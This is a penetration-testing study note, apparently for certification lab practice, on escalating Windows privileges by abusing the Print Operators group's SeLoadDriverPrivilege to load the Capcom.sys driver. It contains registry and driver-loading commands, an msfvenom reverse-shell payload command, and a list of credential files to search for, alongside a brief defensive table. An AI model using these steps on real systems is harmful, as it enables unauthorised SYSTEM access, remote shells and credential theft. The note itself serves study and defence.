---
tags:
  - cpts
  - penetration-testing
  - privilege-escalation
date: "2023-10-17"
status: complete
difficulty: advanced
---

# Print Operators Privilege Escalation

> **🎯 Objective:** Exploit the `Print Operators` group to escalate privileges on a Windows system.

---

## 📋 Overview

The `Print Operators` group grants the `SeLoadDriverPrivilege`, allowing members to load device drivers. This privilege can be exploited using malicious drivers like `Capcom.sys` for SYSTEM-level privilege escalation.

**Key Concepts:**
- SeLoadDriverPrivilege
- Capcom.sys driver
- Registry configuration
- Privilege verification

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
whoami /priv
```

### Service-Specific Enumeration
N/A

### High-Value Targets to Search For
| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SeLoadDriverPrivilege enabled for Print Operators group | Full SYSTEM access possible | High |
| Capcom.sys driver present in system directories | Potential for privilege escalation | Medium |

### Misconfiguration Checklist
- [ ] `SeLoadDriverPrivilege` granted to non-administrative groups
- [ ] Registry keys under `HKEY_CURRENT_USER` modified

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Driver Loading Exploitation
```bash
# Verify privileges (may need UAC bypass first)
whoami /priv

# Add driver reference to registry
reg add HKCU\System\CurrentControlSet\CAPCOM /v ImagePath /t REG_SZ /d "\??\C:\Tools\Capcom.sys"
reg add HKCU\System\CurrentControlSet\CAPCOM /v Type /t REG_DWORD /d 1

# Enable privilege and load driver
EnableSeLoadDriverPrivilege.exe
EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys

# Execute exploit
ExploitCapcom.exe
```

### Attack Vector 2: Non-GUI Exploitation
```bash
# Modify ExploitCapcom.cpp line 292 for reverse shell:
TCHAR CommandLine[] = TEXT("C:\\ProgramData\\revshell.exe");

# Generate reverse shell with msfvenom:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f exe -o revshell.exe
```

### Attack Vector 3: Automated Approach
```bash
EoPLoadDriver.exe System\CurrentControlSet\Capcom c:\Tools\Capcom.sys
ExploitCapcom.exe
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```cmd
# Retrieve flag from SYSTEM shell
type C:\Users\Administrator\Desktop\flag.txt
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
PrivilegeEscalation -> SeLoadDriverPrivilege -> Capcom.sys Driver -> SYSTEM Shell
```

> [!SUCCESS] Print Operators Rule of Thumb
> If `SeLoadDriverPrivilege` is enabled for non-administrative groups, check for exploitable drivers like `Capcom.sys`.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SeLoadDriverPrivilege abuse | Monitor driver loading events and registry modifications | Restrict `SeLoadDriverPrivilege` to administrators only |
| Capcom.sys presence | Scan for unknown drivers in system directories | Keep systems up-to-date with latest security patches |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. The `Print Operators` group grants `SeLoadDriverPrivilege`.
> 2. The `Capcom.sys` driver can be used for SYSTEM privilege escalation.
> 3. Registry configuration is required to load the malicious driver.
> 4. Multiple tools are available for automation.
> 5. This method is mitigated on Windows 10 Version 1803+.

---

## 🔗 Related Topics

- [[Privilege Escalation Techniques]]
- [[Windows Security Hardening]]
- [[Driver Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Print Operators
- [ ] CTF Challenge: Windows PrivEsc
- [ ] Reproduce exploit manually without tools